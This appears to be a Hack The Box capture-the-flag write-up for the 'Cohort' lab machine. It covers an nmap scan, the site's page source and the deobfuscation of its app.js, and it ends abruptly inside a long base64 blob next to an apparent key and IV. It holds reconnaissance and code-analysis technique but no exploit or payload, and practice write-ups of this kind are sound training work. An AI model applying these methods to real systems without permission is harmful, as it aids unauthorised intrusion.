---
title: "Hack The Box Machine Season 11 - Cohort - Easy - Linux"
date: 2026-09-09 03:12:18 +0700
categories: [hack-the-box, machine]
tags: [ctf-challenges, htb, lab, season-11]
render_with_liquid: false
---

Difficulty: Easy - Linux

Start machine and scanning for opening ports

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-522ae26931e873f1b82d6f73398352d3.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ sudo nmap 10.129.19.132 -A -T4
[sudo] password for nhannha:
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-07 00:28 EDT
Nmap scan report for 10.129.19.132
Host is up (0.22s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp  open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to https://cohort.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
443/tcp open  ssl/http nginx 1.24.0 (Ubuntu)
|_ssl-date: TLS randomness does not represent time
| tls-alpn:
|   http/1.1
|   http/1.0
|_  http/0.9
|_http-title: Did not follow redirect to https://cohort.htb/
| ssl-cert: Subject: commonName=cohort.htb/organizationName=Cohort Analytics
| Subject Alternative Name: DNS:cohort.htb, DNS:*.cohort.htb
| Not valid before: 2026-06-01T18:47:07
|_Not valid after:  2126-05-08T18:47:07
|_http-server-header: nginx/1.24.0 (Ubuntu)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 110/tcp)
HOP RTT       ADDRESS
1   257.37 ms 10.10.16.1
2   326.66 ms 10.129.19.132

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 34.86 seconds

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$

```

Not found any special things, access to the web, check page source and founded app.js

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-55c2b9e1e0a9e0e13b1ab99d1249bdd2.png)

```html
<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Cohort Analytics</title>
<meta name="description" content="Cohort Analytics - retention intelligence for subscription teams.">
<link rel="stylesheet" href="[/assets/styles.css](view-source:https://cohort.htb/assets/styles.css)">
</head>
<body>
<div id="app" data-page="home" aria-busy="true">
  <div class="boot"><span class="boot-mark" aria-hidden="true"></span><span>Loading Cohort Analytics</span></div>
</div>
<noscript>
  <div style="max-width:640px;margin:18vh auto;padding:0 24px;font-family:system-ui,sans-serif;color:#15181d;text-align:center;">
    <h1 style="font-size:1.4rem;">JavaScript required</h1>
    <p style="color:#4a5159;">The Cohort Analytics workspace runs in your browser. Please enable JavaScript to continue.</p>
  </div>
</noscript>
<script src="[/assets/app.js](view-source:https://cohort.htb/assets/app.js)" defer></script>
</body>
</html>
```

The code has been obfuscated

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-43c3e30fc2df948e01830aebd791ee4d.png)

```javascript
(function(_0x25ef22,_0x5d3a1a){var _0x2ec8f9=a0_0x41a8,_0x5e6aa1=_0x25ef22();while(!![]){try{var _0xd50d27=parseInt(_0x2ec8f9(0x74e,'ugVw'))/0x1+-parseInt(_0x2ec8f9(0x662,'1EKa'))/0x2*(parseInt(_0x2ec8f9(0x178,'6TP2'))/0x3)+parseInt(_0x2ec8f9(0x581,'%yEn'))/0x4+-parseInt(_0x2ec8f9(0xcaf,'x#6]'))/0x5*(-parseInt(_0x2ec8f9(0xb8d,'Y)[Q'))/0x6)+-parseInt(_0x2ec8f9(0x3fa,'kxTR'))/0x7*(-parseInt(_0x2ec8f9(0x77d,'@Z2e'))/0x8)+parseInt(_0x2ec8f9(0x665,']%Lb'))/0x9+parseInt(_0x2ec8f9(0x6c3,'zUwL'))/0xa*(-parseInt(_0x2ec8f9(0x2d7,'$9sa'))/0xb);if(_0xd50d27===_0x5d3a1a)break;else _0x5e6aa1['push'](_0x5e6aa1['shift']());}catch(_0xf0fc3a){_0x5e6aa1['push'](_0x5e6aa1['shift']());}}}(a0_0x2bc2,0x683db),(function(){var _0x4242bb=a0_0x41a8,_0x181d40={'wlDdb':function(_0x282519,_0x238858){return _0x282519<_0x238858;},'kfYBT':_0x4242bb(0x849,'i8BW')+_0x4242bb(0x410,'$9sa'),'aTXwt':_0x4242bb(0x29a,'fSZf')+'M','WfTJB':function(_0x47786f,_0x4aa8f0){return _0x47786f(_0x4aa8f0);},'RaRmP':function(_0x396246,_0x4ffc26,_0xf24fe){return _0x396246(_0x4ffc26,_0xf24fe);},'ZAhcC':function(_0xfb1162){return _0xfb1162();},'NKusp':_0x4242bb(0xcc5,'c4wr'),'JEFQZ':function(_0x1db4b1,_0x42cee5)

<... snip ...>

;a0_0x2bc2=function(){return _0x2b5fab;};return a0_0x2bc2();}
```

deobfuscate the code

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-449386055dd2a6ed710062db846b1c87.png)

```javascript
(function () {

  var _0x16829b = "NnB02s8+X30K3WtHOjWy4qXJ2F2ihnnSImL6X4GRyZQ=";

  var _0xd4dcec = "fSc+LTJkAMJgRJbQ";

  var _0x5189ce = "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